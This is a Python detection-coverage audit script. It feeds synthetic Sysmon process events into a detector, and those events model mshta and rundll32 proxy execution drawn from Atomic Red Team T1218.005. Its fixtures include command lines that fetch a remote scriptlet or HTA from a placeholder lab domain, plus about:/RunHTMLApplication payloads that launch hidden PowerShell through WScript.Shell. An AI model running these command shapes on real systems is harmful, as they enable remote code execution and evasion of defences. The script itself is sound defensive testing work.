"""Offline source-derived coverage audit; never starts a PoC or reads a URL.

These are representative EID1 shapes, not native command lines captured from
AtomicTestHarnesses. A supplied child models conditional downstream coverage.
"""
from __future__ import annotations

import hashlib
import json
from pathlib import Path
import sys

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT))
from detector.detect import detect

MSHTA = r"C:\Windows\System32\mshta.exe"
RUNDLL = r"C:\Windows\System32\rundll32.exe"
POWERSHELL = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
LOCAL_HTA = r"C:\Users\Quy\lolbins-lab\Test.hta"
UNC_HTA = r"\\DESKTOP-4PC6QO4\C$\Users\Quy\lolbins-lab\Test.hta"
CHILD = "powershell.exe -nop -Command Write-Host 00000000-0000-0000-0000-000000000001; Start-Sleep -Seconds 2; exit"
ENCODED_CHILD = CHILD.replace(" ", "%20")
ABOUT_MSHTA = (
    'about:<hta:application><script language="JScript">'
    'a=new%20ActiveXObject("WScript.Shell");'
    f'a.Run("{ENCODED_CHILD}",0,true);close();</script>\''
)
ABOUT_RUNDLL = (
    'about:"\\..\\mshtml,RunHTMLApplication "'
    '%3Chta:application%3E%3Cscript%20language="JScript"%3E'
    'a=new%20ActiveXObject("WScript.Shell");'
    f'a.Run("{ENCODED_CHILD}",0,true);close();%3C/script%3E'
)
ABOUT_VBS = (
    'about:<hta:application><script language="VBScript">'
    'Close(Execute("CreateObject(""Wscript.Shell"").Run%2 0'
    '""powershell.exe%2 0-nop%2 0-Command%2 0Write-Host%2 0'
    'Hello,%20MSHTA!;Start-Sleep%2 0-Seconds%2 05"""))</script>\''
)


def event(guid: str, image: str, command: str, parent: str, parent_guid: str) -> dict:
    return {
        "EventID": 1, "UtcTime": "2026-11-16 00:00:00.000",
        "Computer": "OFFLINE-AUDIT", "ProcessGuid": guid,
        "Image": image, "OriginalFileName": image.rsplit("\\", 1)[-1],
        "CommandLine": command, "ParentImage": parent,
        "ParentProcessGuid": parent_guid, "ParentCommandLine": parent,
    }


def inspect(case_id: str, image: str, command: str, child_image: str, note: str) -> dict:
    root = event("{" + case_id + "}", image, command, POWERSHELL, "{LAUNCHER}")
    child_command = CHILD if child_image == POWERSHELL else '"' + child_image + '"'
    child = event("{" + case_id + "-CHILD}", child_image, child_command, image, root["ProcessGuid"])
    single = detect([root])[0]
    paired = detect([root, child])
    return {
        "case_id": case_id, "qualification": note,
        "root_event": root, "hypothetical_child_event": child,
        "root_only_rules": [a["rule_id"] for a in single["alerts"]],
        "conditional_child_rules": [a["rule_id"] for a in paired[1]["alerts"]],
        "root_features": single["features"],
        "root_missing_fields": single["missing_fields"],
    }


def main() -> None:
    cases = [
        ("01", MSHTA, "mshta.exe javascript:a=(GetObject('script:https://lab.example.invalid/mshta.sct')).Exec();close();",
         r"C:\Windows\System32\calc.exe", "#1 inline JavaScript, URL replaced with inert fixture domain; hypothetical calc child."),
        ("02", MSHTA, 'mshta vbscript:Execute("CreateObject(""Wscript.Shell"").Run ""powershell -noexit -file C:\\Users\\Quy\\lab\\powershell.ps1"":close")',
         POWERSHELL, "#2 VBScript scheme; substituted lab path, child only if execution succeeds."),
        ("03", MSHTA, 'mshta "C:\\Users\\Quy\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\T1218.005.hta"',
         r"C:\Windows\System32\cmd.exe", "#3 resolved default user path; HTA content itself is not executed."),
        ("04", MSHTA, '"' + MSHTA + '" -Embedding', POWERSHELL,
         "#4 conservative COM-activation shape, NOT a captured or guaranteed CLI. ATH loads a moniker via DCOM, bypassing its prepared command string; root arguments need VM verification."),
        ("05", MSHTA, '"' + MSHTA + '" "' + LOCAL_HTA + '"', POWERSHELL,
         "#5 mshta activation after explorer double-click simulation; assumes file resolves under Users. Exact native CLI needs VM verification."),
        ("06", MSHTA, '"' + MSHTA + '" "https://lab.example.invalid/T1218.005.hta"',
         r"C:\Windows\System32\cmd.exe", "#6 URI shape; inert fixture domain substituted, child conditional."),
        ("07", RUNDLL, '"' + RUNDLL + '" ' + ABOUT_RUNDLL, POWERSHELL,
         "#7 default About/JScript uses rundll32, not mshta; assembled from ATH source and fixed child marker."),
        ("08", MSHTA, '"' + MSHTA + '" "' + ABOUT_MSHTA + '"', POWERSHELL,
         "#8 default About/JScript assembled from ATH source; child modeled conditionally."),
        ("09", MSHTA, '"' + MSHTA + '" "' + UNC_HTA + '"', POWERSHELL,
         "#9 inspected ATH implementation retains default Test.hta name even for TemplatePE. PE content does not imply .exe filename. VM module version unverified."),
        ("10", MSHTA, 'mshta.exe "' + ABOUT_VBS + '"', POWERSHELL,
         "#10 About/VBScript command shape from Atomic markdown, including its %2 0 spelling; execution/decoding untested."),
        ("04-unc-visible-control", MSHTA, '"' + MSHTA + '" "' + UNC_HTA + '"', POWERSHELL,
         "If #4's actual CLI exposes the .hta UNC path, M1 can match. This is an alternative shape, not evidence DCOM produces it."),
        ("05-relative-control", MSHTA, 'mshta Test.hta', POWERSHELL,
         "Relative HTA path falls into path_class other; do not assume M1 from filename alone."),
        ("09-exe-control", MSHTA, 'mshta "\\\\DESKTOP-4PC6QO4\\C$\\Users\\Quy\\lab\\cmd_with_hta.exe"', POWERSHELL,
         "ATH documentation mentions cmd_with_hta.exe, whereas inspected implementation defaults Test.hta. Models extension-related gap only, NOT guaranteed #9 default."),
    ]
    rows = [inspect(*case) for case in cases]
    # These assertions validate the review's claims, not PoC success or expected
    # future detector behavior. Do not change detector to make this audit pass.
    expected_root = {
        "01": ["M1"], "02": ["M1"], "03": ["M1"], "04": [],
        "05": ["M1"], "06": ["M1"], "07": [], "08": [],
        "09": ["M1"], "10": [], "04-unc-visible-control": ["M1"],
        "05-relative-control": [], "09-exe-control": [],
    }
    for row in rows:
        assert row["root_only_rules"] == expected_root[row["case_id"]], row
        assert not row["root_missing_fields"], row
    assert next(r for r in rows if r["case_id"] == "07")["conditional_child_rules"] == []
    for case_id in ("04", "08", "09", "10"):
        assert next(r for r in rows if r["case_id"] == case_id)["conditional_child_rules"] == ["M2"]
    report = {
        "date": "2026-11-16", "scope": "Static source review and offline representative EID1 fixtures; no PoC, URL fetch, VM execution, or detector edits in this script.",
        "detector_sha256": hashlib.sha256((ROOT / "detector/detect.py").read_bytes()).hexdigest(),
        "audit_sha256": hashlib.sha256(Path(__file__).read_bytes()).hexdigest(),
        "sources": {
            "atomic_markdown": "https://github.com/redcanaryco/atomic-red-team/blob/master/atomics/T1218.005/T1218.005.md",
            "ath_code": "https://github.com/redcanaryco/AtomicTestHarnesses/blob/master/Windows/TestHarnesses/T1218.005_Mshta/InvokeHTMLApplication.ps1",
            "ath_older_reference": "https://www.powershellgallery.com/packages/AtomicTestHarnesses/1.9.0.0/Content/TestHarnesses%5CT1218.005_Mshta%5CInvokeHTMLApplication.ps1",
        },
        "source_limits": "Web master references are mutable; no current commit pinned in this review. VM's installed ATH version/actual native CLI are unknown. #4, #5, #9 require particular care before a live coverage claim.",
        "conclusion": "Full coverage of all 10 tests is NOT established. About scheme root gaps reproduced for #7/#8/#10; #8/#10 may alert via M2 if PowerShell child exists. #7 is not rescued by M2 on a direct Rundll32 child. #4 is COM-dependent; #9 .exe cannot be assumed from documentation alone.",
        "cases": rows,
    }
    destination = Path(__file__).with_name("coverage.json")
    with destination.open("x", encoding="utf-8") as stream:
        json.dump(report, stream, ensure_ascii=False, indent=2)
        stream.write("\n")
    for row in rows:
        print(json.dumps({key: row[key] for key in ("case_id", "root_only_rules", "conditional_child_rules")}, ensure_ascii=False))


if __name__ == "__main__":
    main()
